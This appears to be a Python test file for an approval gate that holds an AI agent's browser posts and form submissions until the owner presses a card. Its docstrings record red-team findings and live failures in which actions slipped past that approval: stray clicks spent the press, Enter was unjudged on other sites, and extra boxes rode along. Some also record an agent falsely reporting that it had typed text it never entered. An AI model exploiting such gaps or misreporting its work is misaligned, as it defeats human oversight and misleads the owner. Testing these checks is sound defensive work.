         mock.patch.object(bg, 'outcome', lambda *a, **k: ''), mock.patch.object(bg, 'did', lambda *a, **k: ''):
        bg.after(s, tid, 'run1', f"agent-browser click '{ref}'", 0)


def test_on_a_composer_only_the_act_the_judge_reads_as_publishing_needs_his_card():
    """The live failure, 2026-12-02 (a Reddit post he pressed, a Codex agent): a second road took any click on no box and no link for the Post -
    the composer's Video button spent his press, the real Post was refused "that post already went", and the card read done once the agent left
    the page. One gate now: every act is the judge's; only one it reads as publishing needs a card, and his pressed card covers exactly that one."""
    from taskuary import cardqueue
    s = MemoryStore(); tid = Factory(s).task('Post the four-day close')
    words = 'Day four, done.\n\nNorthwind closes the month in four days.'
    rid, post = _x_card(s, tid, words)
    box = [{'k': 'text', 't': 'textarea', 'f': 0, 'v': words}]
    state = lambda: cardqueue.post_state(s.get_review(rid))
    assert _composer(s, tid, '@e11', box) and len(_held(s, tid)) == 1, 'before his press the Post is a card of its own'
    s._exec("UPDATE review SET Status='closed_unsent' WHERE TaskId=? AND ReviewId<>?", (tid, rid)); _pressed(s, rid, post)
    for ref in ('@e10', '@e12', '@e13'): assert _composer(s, tid, ref, box) == '', ref
    assert _held(s, tid) == [] and state() == 'handing', 'Video, Bold and Add flair send nothing: no card, and his press untouched'
    assert _composer(s, tid, '@e11', box + [{'k': 'b', 't': 'textarea', 'f': 0, 'v': 'and a second post'}]) and len(_held(s, tid)) == 1, \
        "other words on the page are not his card's act"
    s._exec("UPDATE review SET Status='closed_unsent' WHERE TaskId=? AND ReviewId<>?", (tid, rid))
    assert _composer(s, tid, '@e11', box) == '' and _held(s, tid) == [], 'his words on its site: his press covers its Post'
    assert state() == 'handing', 'nothing is read as sent before it ran'
    assert _composer(s, tid, '@e11', box) == '' and _held(s, tid) == [], 'a Post that did not go is tried again under the same press, never "already went"'


def test_under_his_card_which_act_was_its_post_is_what_the_act_did_never_a_controls_words():
    """His live app, 2026-12-02: the judge read the composer's Video button as publishing too - it ran under his press and was taken for the
    card's Post, the words still in the box; the code judge, 2026-12-02: the send was then picked by its label. Every act his card covers runs;
    the page read after it says what it did: words still in the composer put nothing up, gone from it is sent, and a new post carrying them is up."""
    from taskuary import cardqueue
    s = MemoryStore(); tid = Factory(s).task('Post the harbor opening')
    words = 'Harbor Bakery opens at 6 am on weekdays.'
    rid, post = _x_card(s, tid, words); _pressed(s, rid, post)
    box, state = [{'k': 'text', 't': 'textarea', 'f': 0, 'v': words}], lambda: cardqueue.post_state(s.get_review(rid))
    for ref in ('@e10', '@e12'):
        assert _composer(s, tid, ref, box) == '' and _held(s, tid) == []
        _ran(s, tid, ref, held=True); assert state() == 'handing', f'{ref} left the words in the box: his card untouched'
    assert _composer(s, tid, '@e11', box) == ''
    _ran(s, tid, '@e11', held=False); assert state() == 'unconfirmed', 'the words left the composer: sent, and its agent checks it'
    _ran(s, tid, '@e11', held=False, up=True, link='https://x.example/harbor/status/1')
    assert state() == 'posted' and cardqueue.posted(s.get_review(rid))['url'] == 'https://x.example/harbor/status/1', 'a new post carries them: up, at its own link'
    bg._PAGES.pop('run1', None)


def test_a_post_that_went_up_with_its_picture_says_so_from_the_record():
    """The recorded re-walk, 2026-12-02: the post went up on Mastodon with its picture, and its card read only "Posted on Mastodon" and its
    link - though what came of it (went_up) kept that the picture went. The card says it from that record, as it says when it did not."""
    from taskuary import card, cardqueue
    s = MemoryStore(); tid = Factory(s).task('Post the ledger export change')
    rid, post = _x_card(s, tid, 'The ledger export now rounds totals to cents.', image='ledger-export.png'); _pressed(s, rid, post)
    assert cardqueue.went_up(s, s.get_review(rid), 'https://x.example/northwind/status/7', True)
    assert card.view(s, s.get_review(rid))['words'] == 'Posted on X with its picture - https://x.example/northwind/status/7.'


def test_a_settled_post_keeps_where_it_stands_beside_its_card():
    """Walk 6: X's tab read "Posted on X with its picture - <link>" while it was live and only "✓ Posted" once it settled, Mastodon's the same:
    the settled card kept its post card under `post`, over the view's own `post` (posted), and the view sent stripped both. Kept apart, the
    settled view still says where the post stands, and so what came of it."""
    from taskuary import card, cardqueue
    s = MemoryStore(); tid = Factory(s).task('Post the ledger export change')
    rid, post = _x_card(s, tid, 'The ledger export now rounds totals to cents.', image='ledger-export.png'); _pressed(s, rid, post)
    assert cardqueue.went_up(s, s.get_review(rid), 'https://x.example/northwind/status/7', True)
    f = card.final(s, [s.get_review(rid)], on=True)[str(rid)]
    assert card.shown(f)['post'] == 'posted' and card.shown(f)['words'].startswith('Posted on X with its picture')
    assert card.kept_card(f)['ReviewId'] == rid, 'its post card is kept beside the view'
    old = {**{k: v for k, v in f.items() if k != 'card'}, 'post': card.kept_card(f)}           # ...one settled before, its card under `post`
    assert card.kept_card(old)['ReviewId'] == rid and 'post' not in card.shown(old)


def test_a_post_that_went_up_is_never_read_stopped_without_finishing_whichever_road_put_it_up():
    """His live app, 2026-12-02 (task 1514): the Reddit tab read "the agent stopped without finishing it" while that very post stood on the
    site - its Post ran under his press, its words left the box, and the agent's turn ended without saying its goal was met. Whichever road
    sends the form that holds a tab's words - the act his press covered, or the agent's later act he approved after the tab failed - what came
    of it is kept on THAT tab: posted, its link, and that its picture did not go with it. The card's view reads it."""
    from taskuary import card, cardqueue, general, signin
    words, link = 'Harbor Bakery opens at 6 am on weekdays.', 'https://x.example/harborbakery/status/1'
    box = [{'k': 'text', 't': 'textarea', 'f': 0, 'v': words}]
    snap = '- textbox "Body" [ref=e9]\n- button "Photo" [ref=e10]\n- button "Post" [ref=e11]'
    url = 'https://' + __import__('taskuary.connectorcatalog', fromlist=['x']).by_type('x')['hosts'][0] + '/compose/post'
    pg = {'url': url, 'open': True, 'elements': snap, 'name': 'X', 'fields': box}
    page = {'url': url, 'fields': box}                                   # ...the page as it is now: the post's own page once it went
    def sent(sid, *a): page.update(url=link, fields=[]); return 0, 'Done'
    browser = [mock.patch.object(browserview, 'state', lambda sid, fresh=False: {'open': True, 'url': page['url']}),
               mock.patch.object(signin, 'form_state', lambda sid: {'href': page['url'], 'fields': page['fields']}),
               mock.patch.object(signin, 'acting', lambda *a, **k: None), mock.patch.object(bg, 'outcome', lambda *a, **k: ''),
               mock.patch.object(bg, 'did', lambda *a, **k: ''), mock.patch.object(bg, '_tell', lambda *a, **k: None),
               mock.patch('taskuary.sitepost.mark', lambda c, w: None), mock.patch('taskuary.signin.looking', lambda sid, f, default=None: f(None)), mock.patch('taskuary.sitepost.seen', lambda c, w: {'held': page['url'] != link, 'up': page['url'] == link, 'link': link})]           # ...the page shows the post once it went
    def ends(s, tid, rid):
        next_second()                                    # ...its end comes after the act, by the clock the store keeps (seconds)
        s.audit('review', rid, general.TOLD, 'taskuary')
        cardqueue.turn_over(s, tid)
    said = lambda s, rid: card.view(s, s.get_review(rid))
    want = f'Posted on X - {link}. Its picture is not on it.'
    # ...THE ACT HIS PRESS COVERED: its Post ran and the words left the box - the turn that ends saying nothing of it settles it posted
    s = MemoryStore(); tid = Factory(s).task('Post the harbor opening')
    rid, post = _x_card(s, tid, words, image='opening.png'); _pressed(s, rid, post)
    speaks = {'big': True, 'kind': 'speaks', 'sure': True, 'irreversible': True, 'what': 'Publish your post'}
    ask = lambda brain, system, user, want=None, need=(), **kw: SimpleNamespace(data={'acts': [speaks for _ in re.findall(r'^ACT \d+:', user, re.M)]})
    for m in browser: m.start()
    try:
        bg.SEEN.clear(); bg._PAGES['run1'] = pg
        with mock.patch.object(bg, 'page', return_value=pg), mock.patch('taskuary.llm.ask_json', ask), mock.patch.object(bg, 'watch', None):
            assert bg.check(s, tid, 'run1', "agent-browser click '@e11'", Brain(None)) == {}
        sent('run1')
        bg.after(s, tid, 'run1', "agent-browser click '@e11'", 0)
        ends(s, tid, rid)
        assert (said(s, rid)['state'], said(s, rid)['words'], said(s, rid)['url']) == ('done', want, link), said(s, rid)
        # ...A TAB THAT FAILED, THEN THE SAME WORDS PUT UP BY THE AGENT'S NEXT ACT, HELD AND APPROVED: that tab reads posted
        s = MemoryStore(); tid = Factory(s).task('Post the harbor opening')
        rid, post = _x_card(s, tid, words, image='opening.png'); _pressed(s, rid, post)
        page.update(url=url, fields=box); ends(s, tid, rid)
        assert said(s, rid)['state'] == 'failed' and cardqueue.UNFINISHED in said(s, rid)['words'], said(s, rid)
        assert _composer(s, tid, '@e11', box) != '' and len(held := _held(s, tid)) == 1, 'not his card any more: its Post waits for his press'
        with mock.patch.object(bg, 'held_tab', return_value=''), mock.patch.object(bg, 'page', return_value={'url': url, 'elements': snap}):
            bg._perform(s, tid, held[0], run=sent)
        assert (said(s, rid)['state'], said(s, rid)['words'], said(s, rid)['url']) == ('done', want, link), said(s, rid)
    finally:
        for m in browser: m.stop()
        bg._PAGES.pop('run1', None)


def test_a_post_whose_post_ran_is_never_posted_by_its_turns_end_and_never_posted_again_by_a_stopped_run():
    """The same live failure: the agent clicked the composer's Video button, then opened another page - the words left the box with it, and the
    card read posted. Leaving the page settles nothing; after the Post his press covered, the card reads posting - and posted only once the site
    shows it (the owner's written OK, 2026-12-13: "press post should say posting and then check if it went then status should be posted"). Its
    turn's end, its run stopped or not, is no proof: not confirmed, never a Try again that could post it twice. A connection's receipt is its own
    proof (below)."""
    from taskuary import card, cardqueue, general
    s = MemoryStore(); tid = Factory(s).task('Post the new opening hours')
    words = 'Harbor Bakery now opens at 6 am on weekdays.'
    box = [{'k': 'text', 't': 'textarea', 'f': 0, 'v': words}]
    def after(cmd):
        with mock.patch.object(bg, 'outcome', lambda *a, **k: ''), mock.patch.object(bg, 'did', lambda *a, **k: ''):
            return bg.after(s, tid, 'run1', cmd, 0)
    def ends(rid, met):
        next_second()                                    # ...its end comes after the act, by the clock the store keeps (seconds)
        s.audit('review', rid, general.TOLD, 'taskuary')
        cardqueue.turn_over(s, tid, ended=not met)
    for met in (True, False):
        rid, post = _x_card(s, tid, words); _pressed(s, rid, post)
        assert _composer(s, tid, '@e10', box) == ''
        assert after('agent-browser open https://x.com/explore') == '' and cardqueue.handed(s.get_review(rid)), 'leaving the page settles nothing'
        assert _composer(s, tid, '@e11', box) == ''
        assert after("agent-browser click '@e11'") == '' and cardqueue.handed(s.get_review(rid))
        assert card.lines(s, tid)[0]['line'] == 'the X post is posting - not yet seen on the site', card.lines(s, tid)
        ends(rid, met)
        r = s.get_review(rid)
        assert not cardqueue.handed(r) and cardqueue.post_state(r) == cardqueue.NOT_SEEN, (met, cardqueue.post_state(r))
        assert r['Status'] == 'approved' and not r.get('ActRetry') and not cardqueue.posted(r), (met, r['Status'])


def test_a_connector_receipt_is_the_proof_its_card_went():
    "On a connection, what the service handed back (the post's address) is the proof: the card is done with it, no page read."
    from taskuary import card, outbound, reports
    s = MemoryStore(); tid = Factory(s).task('Post the stroller piece')
    p = {'action': 'run_tool', 'type': 'reddit_post', 'subreddit': 'strollers', 'title': 'Strollers then and now', 'text': 'A short history.'}
    rid = s.add_review({'TaskId': tid, 'Kind': 'action', 'Status': 'pending', 'DraftText': json.dumps(p)})
    with mock.patch.dict(reports.REGISTRY, {'reddit_post': lambda cfg: {'rows': [{'url': 'https://reddit.example/r/strollers/1'}]}}), \
         mock.patch.object(reports, 'resolve_cfg', lambda st, cfg: cfg), mock.patch.object(outbound, 'connect_fix', lambda *a, **k: None):
        verdicts.decide(s, s.get_review(rid), 'approve')
    r = s.get_review(rid)
    assert card.of_review(s, r)['state'] == 'done' and json.loads(r['FinalText'])['result']['url'] == 'https://reddit.example/r/strollers/1'


def test_a_post_card_carries_a_video_on_any_network_and_only_that_file_rides_its_press():
    """The live failure: the Reddit card pinned a PNG and the MP4 it was for lived only in its reason - only LinkedIn cards could carry a video.
    A card carries the file its act needs, on any network; on the page, his press covers that file and no other."""
    from taskuary import outputs
    s = MemoryStore(); tid = Factory(s).task('Post the demo clip')
    d = outputs.folder(tid); d.mkdir(parents=True, exist_ok=True); (d / 'demo.mp4').write_bytes(b'\x00\x00\x00\x18ftypmp42' + b'\x00' * 64)
    for t in ('reddit_post', 'x_post', 'mastodon_post'):
        assert proposals.picture_why(tid, {'type': t, 'image': 'demo.mp4'}) == '', t
    words = 'The month closes in four days - watch how.'
    rid, post = _x_card(s, tid, words, image='demo.mp4', **{proposals.PINNED: proposals.picture_print(tid, {'image': 'demo.mp4'})}); _pressed(s, rid, post)
    box, clip = {'k': 'text', 't': 'textarea', 'f': 0, 'v': words}, lambda n: {'k': 'media', 't': 'file', 'f': 0, 'v': f'C:\\fakepath\\{n}'}
    assert "a file other than his card's" in _composer(s, tid, '@e11', [box, clip('other.mp4')]) and len(_held(s, tid)) == 1
    s._exec("UPDATE review SET Status='closed_unsent' WHERE TaskId=? AND ReviewId<>?", (tid, rid))
    assert _composer(s, tid, '@e11', [box, clip('demo.mp4')]) == '' and _held(s, tid) == []


def test_an_upload_by_the_button_that_opens_the_file_picker_sets_the_file(tmp_path):
    """The live failure: the composer's file box is hidden behind its Video button, and the browser's upload answered "Node is not a file
    input element". The button is pressed with the file picker intercepted, and the files go to the box it was opened for - any site."""
    from taskuary import webtools
    s = MemoryStore(); tid = Factory(s).task('Post the demo clip')
    f = tmp_path / 'demo.mp4'; f.write_bytes(b'clip')
    calls = []
    class Cdp:
        events = []
        def call(self, m, p=None, **k): calls.append((m, p)); return {}
        def drain(self): out, Cdp.events = Cdp.events, []; return out
        def close(self): pass
    def run(sid, args, wait, tag, cwd=None):
        if args[0] == 'upload': return 1, 'Error: Node is not a file input element'
        if args == ['click', '@e10']: Cdp.events.append({'method': 'Page.fileChooserOpened', 'params': {'backendNodeId': 41, 'mode': 'selectSingle'}})
        return 0, ''
    with mock.patch('taskuary.signin.connect', lambda sid: Cdp()), mock.patch.object(bg, '_run', run), mock.patch.object(gate, 'judge', lambda *a, **k: ''), \
         mock.patch.object(bg, 'after', lambda *a, **k: ''):
        out = webtools._act(s, tid, 'run1', ['upload', '@e10', str(f)])
    assert ('Page.setInterceptFileChooserDialog', {'enabled': True}) in calls, calls
    assert ('DOM.setFileInputFiles', {'files': [str(f.resolve())], 'backendNodeId': 41}) in calls and 'demo.mp4' in out, out
    assert calls[-1] == ('Page.setInterceptFileChooserDialog', {'enabled': False}), 'the picker is the browser\'s own again after'


def test_a_fill_that_reached_the_page_without_its_box_or_whose_box_stayed_empty_says_so_in_its_own_answer():
    """Walk 27, 2026-11-28: a supplier form behind a sign-in. In PowerShell `agent-browser fill @e10 "12-3456789"` reaches the program as
    `fill "12-3456789"` - the shell eats the bare @e10 - and agent-browser 0.41 answers it "Done", exit 0, with nothing typed. Three fills went
    so: the step rows read "Typed into a box", the site took the form without the tax ID, address and email, and the agent said it had
    registered them. A call's answer is what the page holds: a fill missing its box is not run; a fill whose box is empty after it failed."""
    s = MemoryStore(); tid = Factory(s).task('Register Harbor Bakery on the supplier portal')
    bg._PAGES['run1'] = {'url': 'https://portal.vendor.example/register', 'name': 'vendor.example',
                         'elements': '- textbox "Legal business name" [ref=e9]\n- textbox "Tax ID (EIN)" [ref=e10]\n- button "Submit registration" [ref=e8]'}
    no = bg.check(s, tid, 'run1', 'agent-browser fill "12-3456789"', Brain({}))
    assert no['hookSpecificOutput']['permissionDecision'] == 'deny', 'a fill that lost its box is never run - the program would answer it Done'
    assert 'fill takes a control and then the words, and got only 12-3456789' in gate.reason(no), gate.reason(no)
    assert bg.check(s, tid, 'run1', 'agent-browser fill "@e10" "12-3456789"', Brain({})) == {}
    def after(holds):
        with mock.patch.object(bg, 'outcome', lambda *a, **k: ''), mock.patch.object(bg, '_run', lambda sid, a, w, t: (0, holds) if a[:2] == ['get', 'value'] else (0, '')):
            return bg.after(s, tid, 'run1', 'agent-browser fill "@e10" "12-3456789"', 0)
    out = after('')
    assert out == 'TASKUARY-DID: Tried to type into the "Tax ID (EIN)" textbox on vendor.example - the box is empty after it' and bg.failed(out), out
    out = after('12-3456789\n')
    assert out == 'TASKUARY-DID: Typed into the "Tax ID (EIN)" textbox on vendor.example - the box holds it' and not bg.failed(out), out


class HisOnePressPost(unittest.TestCase):
    """Security round 7 (R7-04/05/15/16/28): his press on a post card is his yes for that site's Post of exactly its words - and the click was
    judged on a page read before the line's own fill, "his words in any box" let a second box ride along, the yes never expired and could post
    twice, an upload before his press or in a failed command was never looked at, and case and line breaks of his words could change. One
    rule now, decided before each act runs, against the card itself. Invented people."""
    WORDS = 'Day four, done.\n\nNorthwind closes the month in four days.'
    SNAP = '- textbox "What is happening?!" [ref=e9]\n- button "Add photo" [ref=e10]\n- button "Post" [ref=e11]'

    def setUp(self):
        from taskuary import connectorcatalog as cat, outputs
        self.site = 'https://' + cat.by_type('x')['hosts'][0]
        self.s = MemoryStore(); self.tid = Factory(self.s).task('Post the four-day close')
        self.d = outputs.folder(self.tid); self.d.mkdir(parents=True, exist_ok=True)
        (self.d / 'close.png').write_bytes(b'the chart he saw'); (self.d / 'other.png').write_bytes(b'another picture')

    def handed(self, pic='close.png', **more):
        self.s._exec("UPDATE review SET Status='closed_unsent' WHERE TaskId=?", (self.tid,))
        post = {'action': 'run_tool', 'type': 'x_post', 'network': 'X', 'text': self.WORDS, **more,
                **({'image': pic, proposals.PINNED: proposals.picture_print(self.tid, {'image': pic})} if pic else {})}
        self.card = self.s.add_review({'TaskId': self.tid, 'Kind': 'action', 'Status': 'pending', 'DraftText': json.dumps(post), 'Reason': 'the agent proposes to post on X'})
        self.s.decide_review(self.card, 'approved', json.dumps({**post, 'result': {}}), 'owner', post='handing')       # ...he pressed Post via the browser

    def check(self, cmd, boxes=(), url=None, cwd=''):
        pg = {'url': url or self.site + '/compose/post', 'open': True, 'elements': self.SNAP, 'name': 'X', 
              'fields': [{'k': f'b{i}', 't': 'textarea', 'f': 0, 'v': v} for i, v in enumerate(boxes)]}
        speaks = {'big': True, 'kind': 'speaks', 'sure': True, 'irreversible': True, 'what': 'Post to your X account'}
        bg._PAGES['run1'] = pg
        with mock.patch.object(bg, 'page', return_value=pg), verdict(speaks), mock.patch.object(bg, 'watch', None), \
             mock.patch.object(bg, '_run', lambda sid, a, w, t: (0, '')), mock.patch('taskuary.signin.acting', lambda *a, **k: None):
            out = bg.check(self.s, self.tid, 'run1', cmd, Brain(None), cwd)
        held = [json.loads(r['DraftText']) for r in self.s._rows("SELECT * FROM review WHERE TaskId=? AND Kind='action' AND Status='pending'", (self.tid,))]
        return gate.reason(out) if out else '', held

    def test_same_name_different_picture_needs_a_new_press(self):
        import hashlib
        self.handed()
        upload = {'sha256': hashlib.sha256(b'the chart he saw').hexdigest()}
        pg = {'url': self.site + '/compose/post', 'fields': [
            {'t': 'textarea', 'v': self.WORDS},
            {'t': 'file', 'v': 'close.png', 'files': [upload]}]}
        assert bg.covered(self.s, self.tid, pg)[1] == ''
        upload['sha256'] = 'different'
        assert 'attachment differs' in bg.covered(self.s, self.tid, pg)[1]
        pg['incomplete'] = True
        assert 'could not be verified' in bg.covered(self.s, self.tid, pg)[1]

    def test_a_second_box_with_other_words_never_rides_on_his_press(self):            # R7-05
        self.handed()
        said, held = self.check("agent-browser click '@e11'", boxes=[self.WORDS, 'and a second post of the thread'])
        self.assertEqual(len(held), 1); self.assertIn('words other than his card', held[0]['why'])

    def test_the_post_is_the_first_act_of_its_line(self):                                   # R7-04
        self.handed()
        said, held = self.check("agent-browser batch 'fill @e9 x' 'click @e11'", boxes=[self.WORDS])
        self.assertEqual(len(held), 1); self.assertIn('not the first act', held[0]['why'])
        self.s._exec("UPDATE review SET Status='closed_unsent' WHERE TaskId=? AND ReviewId<>?", (self.tid, self.card))
        self.assertEqual(self.check("agent-browser click '@e11'", boxes=[self.WORDS]), ('', []))
        from taskuary import cardqueue
        self.assertEqual(cardqueue.post_state(self.s.get_review(self.card)), 'handing', 'it ran under his press - what it did is read after it (went)')

    def test_a_yes_not_spent_in_time_expires(self):                                         # R7-15
        self.handed(None)                                       # ...a card with no picture: nothing else holds it
        self.s._exec("UPDATE review SET DecidedAt='2026-01-02 09:00:00' WHERE ReviewId=?", (self.card,))
        said, held = self.check("agent-browser click '@e11'", boxes=[self.WORDS])
        self.assertEqual(len(held), 1, 'an old press is no yes: it waits for his press')

    def test_a_held_browser_act_is_remembered_as_the_exact_act(self):                       # R7-01, the browser part
        from taskuary import verdicts
        self.handed()
        self.check("agent-browser click '@e11'", boxes=['Approved words.'], url='https://pay.vendor.example/send')
        [rv] = self.s._rows("SELECT * FROM review WHERE TaskId=? AND Kind='action' AND Status='pending'", (self.tid,))
        with mock.patch.object(bg, '_perform', return_value={'performed': 'done'}): verdicts.decide(self.s, rv, 'approve')
        said, held = self.check("agent-browser click '@e11'", boxes=['Other words, to someone else.'], url='https://pay.vendor.example/send')
        self.assertEqual(len(held), 1, 'the same control on the same site with other words is a new card')


def test_an_enter_in_the_box_of_a_post_he_handed_over_is_a_line_of_it_never_a_second_post_card():
    """Walk 24, 2026-11-25 (the Claude CLI): writing the X post he had handed over, the agent pressed Enter for a line break in the post box,
    and the judge called the key "Post ... to your X account" - a second card for one post, which the agent withdrew itself. A fact of the
    page: the focus is in a box of many lines, where Enter adds a line; the post's send is its own press. Where no post of his is being
    written, or the focus is in a one-line box, what an Enter does is still the judge's to read.
    Red team round 5: with that post in flight an Enter passed unjudged on ANY page - a chat's box on another site, where Enter sends. It is
    a line of the post only on the site its card goes to, in a box that holds words of that post and nothing else."""
    from taskuary import connectorcatalog as cat
    site = 'https://' + cat.by_type('x')['hosts'][0]            # ...the card's own site, as the catalogue names it
    s = MemoryStore(); tid = Factory(s).task('Post the four-day close')
    post = {'action': 'run_tool', 'type': 'x_post', 'network': 'X', 'text': 'Day four, done.\n\nNorthwind closes the month in four days.'}
    card = s.add_review({'TaskId': tid, 'Kind': 'action', 'Status': 'pending', 'DraftText': json.dumps(post), 'Reason': 'the agent proposes to post on X'})
    snap = '- textbox "What is happening?!" [ref=e9]\n- button "Post" [ref=e11]'
    speaks = {'big': True, 'kind': 'speaks', 'sure': True, 'irreversible': True, 'what': 'Post "Day four, done." to your X account'}
    held = lambda: [json.loads(r['DraftText']) for r in s._rows("SELECT * FROM review WHERE TaskId=? AND Kind='action' AND Status='pending'", (tid,))
                    if json.loads(r['DraftText']).get('action') == 'browser_act']
    def enter(multi, url=site + '/compose/post', typed='Day four, done.'):
        pg = {'url': url, 'open': True, 'elements': snap, 'name': 'X', 'multi': multi, 'typed': typed, 'fields': [{'k': 'text', 't': 'textarea', 'f': 0, 'v': 'Day four, done.'}]}
        with mock.patch.object(bg, 'page', return_value=pg), verdict(speaks), mock.patch.object(bg, 'watch', None), \
             mock.patch.object(bg, '_run', lambda sid, a, w, t: (0, '')), mock.patch('taskuary.signin.acting', lambda *a, **k: None):
            return bg.check(s, tid, 'run1', 'agent-browser press Enter', Brain(None))
    s.decide_review(card, 'approved', json.dumps({**post, 'result': {}}), 'owner', post='handing')            # ...he pressed Post via the browser
    assert enter(True) == {} and held() == [], 'a line break in the post box is the agent\'s typing'
    assert enter(True, typed='Day four, done.\n\nNorthwind closes') == {} and held() == [], 'and the next one, further into the post'
    for n, (why, kw) in enumerate((('a chat on another site, where Enter sends', {'url': 'https://chat.vendor.example/room/7'}),
                                   ('a box on its site that holds other words: a message, not the post', {'typed': 'Erin, the numbers are attached'}),
                                   ('an empty box: nothing says it is the post\'s', {'typed': ''})), 1):
        out = enter(True, **kw)
        assert out and out['hookSpecificOutput']['permissionDecision'] == 'deny', why
    out = enter(False)
    assert out['hookSpecificOutput']['permissionDecision'] == 'deny' and held(), 'in a one-line box an Enter sends its form: the judge\'s word stands'


def test_the_last_press_of_a_post_is_never_put_to_him_over_an_empty_box_the_agent_is_told_what_is_missing():
    """Walk 24, 2026-11-25 (HIPAA AI): Post via the browser pressed; the agent uploaded the picture, clicked Post and said "I have entered your
    X post text" - the post box was empty, and an Approve stood over it (he caught it). A fact of the page: the card he handed over has
    words, and no box of the page holds any. The agent is answered with what is missing and no card is raised; the post typed in, the same
    press is held as ever, saying what the page holds. Pressed again over a box still empty, it is answered the same - never an Approve."""
    s = MemoryStore(); tid = Factory(s).task('Post the four-day close')
    post = {'action': 'run_tool', 'type': 'x_post', 'network': 'X', 'text': 'Northwind now closes its books in four days.', 'image': 'close.png'}
    card = s.add_review({'TaskId': tid, 'Kind': 'action', 'Status': 'pending', 'DraftText': json.dumps(post), 'Reason': 'the agent proposes to post on X'})
    s.decide_review(card, 'approved', json.dumps({**post, 'result': {}}), 'owner', post='handing')            # ...he pressed Post via the browser
    snap = '- textbox "What is happening?!" [ref=e9]\n- button "Add photo" [ref=e10]\n- button "Post" [ref=e11]'
    speaks = {'big': True, 'kind': 'speaks', 'sure': True, 'irreversible': True, 'what': 'Publish your post on X'}
    pic, words = {'k': 'media', 't': 'file', 'f': 0, 'v': 'C:\\fakepath\\close.png'}, {'k': 'text', 't': 'textarea', 'f': 0, 'v': 'Northwind now closes its books in four days.'}
    held = lambda: [json.loads(r['DraftText']) for r in s._rows("SELECT * FROM review WHERE TaskId=? AND Kind='action' AND Status='pending'", (tid,))
                    if json.loads(r['DraftText']).get('action') == 'browser_act']
    def click(fields):
        from taskuary import connectorcatalog as cat
        pg = {'url': 'https://' + cat.by_type('x')['hosts'][0] + '/home', 'open': True, 'elements': snap, 'fields': fields, 'name': 'X'}
        with mock.patch.object(bg, 'page', return_value=pg), verdict(speaks), mock.patch.object(bg, 'watch', None), mock.patch.object(bg, '_run', lambda sid, a, w, t: (0, '')), \
             mock.patch('taskuary.signin.acting', lambda *a, **k: None):
            return gate.reason(bg.check(s, tid, 'run1', "agent-browser click '@e11'", Brain(None)))
    said = click([pic])
    assert held() == [], 'no Approve stands over an empty box'
    assert "the page's box is empty" in said and 'the file close.png' in said and 'Type the post' in said, said
    assert click([pic]) == said and held() == [], 'pressed again over the same empty box: the same answer, and still no card'
    assert click([words, pic]) == '' and held() == [], 'the post typed in beside its picture: his press covers its Post'


def test_a_click_that_names_no_control_is_never_put_to_him_the_agent_is_told_the_fix():
    """Walk 26, 2026-11-27 (HIPAA AI): the post typed and its picture on the page, the agent ran `agent-browser click @e6` bare in PowerShell,
    which takes @e6 as its own - so `click` reached the gate naming nothing. It was held as the post's last press; he approved it twice, and
    each ran a click on nothing: "the page did not take it". A press with nothing to press is no card: the agent is answered with the fix."""
    s = MemoryStore(); tid = Factory(s).task('Post the four-day close')
    post = {'action': 'run_tool', 'type': 'x_post', 'network': 'X', 'text': 'Northwind now closes its books in four days.'}
    card = s.add_review({'TaskId': tid, 'Kind': 'action', 'Status': 'pending', 'DraftText': json.dumps(post), 'Reason': 'the agent proposes to post on X'})
    s.decide_review(card, 'approved', json.dumps({**post, 'result': {}}), 'owner', post='handing')            # ...he pressed Post via the browser
    pg = {'url': 'https://x.example/home', 'open': True, 'elements': '- textbox "What is happening?!" [ref=e4]\n- button "Post" [ref=e6]', 'name': 'X',
          'fields': [{'k': 'text', 't': 'textarea', 'f': 0, 'v': 'Northwind now closes its books in four days.'}]}
    speaks = {'big': True, 'kind': 'speaks', 'sure': True, 'irreversible': True, 'what': 'Post to X'}
    def click(cmd):
        with mock.patch.object(bg, 'page', return_value=pg), verdict(speaks), mock.patch.object(bg, 'watch', None), mock.patch.object(bg, '_run', lambda sid, a, w, t: (0, '')), \
             mock.patch('taskuary.signin.acting', lambda *a, **k: None):
            return bg.check(s, tid, 'run1', cmd, Brain(None))['hookSpecificOutput']['permissionDecisionReason']
    held = lambda: [p for r in s._rows("SELECT * FROM review WHERE TaskId=? AND Kind='action' AND Status='pending'", (tid,))
                    if (p := json.loads(r['DraftText'])).get('action') == 'browser_act']
    said = click('agent-browser click')
    assert held() == [], 'a click on nothing is never his to approve'
    assert 'click names nothing to click' in said and 'Give its ref' in said, said
    click('agent-browser click "@e6"')
    assert [p['args'] for p in held()] == [['click', '@e6']], 'named, the same press is held as ever'


def test_his_no_on_a_post_card_vetoes_no_other_ask_on_its_site():
    """His no is told to the agent once, as his (locked rule 3); a new card is itself the ask, and his press its consent. A dismissed Bluesky
    card left its site answered "his no stands" until he wrote (a second "since he wrote" road): the site reads the same after it as before."""
    s = MemoryStore()
    tid = s.create_task({'Title': 'Posts about the ledger portal', 'Kind': 'general', 'Status': 'in_progress'}, 'owner')
    before = bg.card_first(s, tid, 'https://bsky.app/login')
    rid = s.add_review({'TaskId': tid, 'Kind': 'action', 'Status': 'pending', 'Reason': 'post on Bluesky',
                        'DraftText': json.dumps({'action': 'run_tool', 'type': 'bluesky_post', 'text': 'The ledger portal is live.'})})
    s.decide_review(rid, 'rejected', None, 'owner')
    assert bg.card_first(s, tid, 'https://bsky.app/login') == before


def test_his_press_on_a_held_submit_tells_its_agent_the_page_that_came_back():
    """Both engines' eval round (a supplier registration, reviewed, a restart, then his Submit): the agent was told the address the press left -
    the same as before it - and never the portal's own reference on the page that came back, which no address brings back. It hears the page
    after his press as every act of its browser answers it."""
    from taskuary import webtools, events, general, signin
    s = MemoryStore(); tid = Factory(s).task('Register Northwind Catering as a supplier')
    p = {'action': 'browser_act', 'sid': 'run1', 'args': ['click', '@e8'], 'command': 'agent-browser click @e8', 'what': 'click the "Submit registration" button',
         'site': 'portal.vendor.example', 'url': 'https://portal.vendor.example/register'}
    came = 'PAGE https://portal.vendor.example/register\n- heading "Registration received" [level=2, ref=e14]\n- StaticText "Thank you. Reference PR-7731."'
    told = []
    with mock.patch.object(browserview, 'state', return_value={'open': True, 'url': p['url']}), mock.patch.object(bg, 'held_tab', return_value=''), \
         mock.patch.object(signin, 'form_state', return_value={}), mock.patch.object(signin, 'acting'), \
         mock.patch.object(bg, 'page', return_value={'url': p['url'], 'elements': ''}), mock.patch.object(webtools, '_look', lambda sid, a: came), \
         mock.patch.object(general, 'to_agent', lambda st, t, said='', *a, **k: told.append(said) or 'woke'):
        out = bg._perform(s, tid, p, run=lambda sid, a: (0, '✓ Done'))
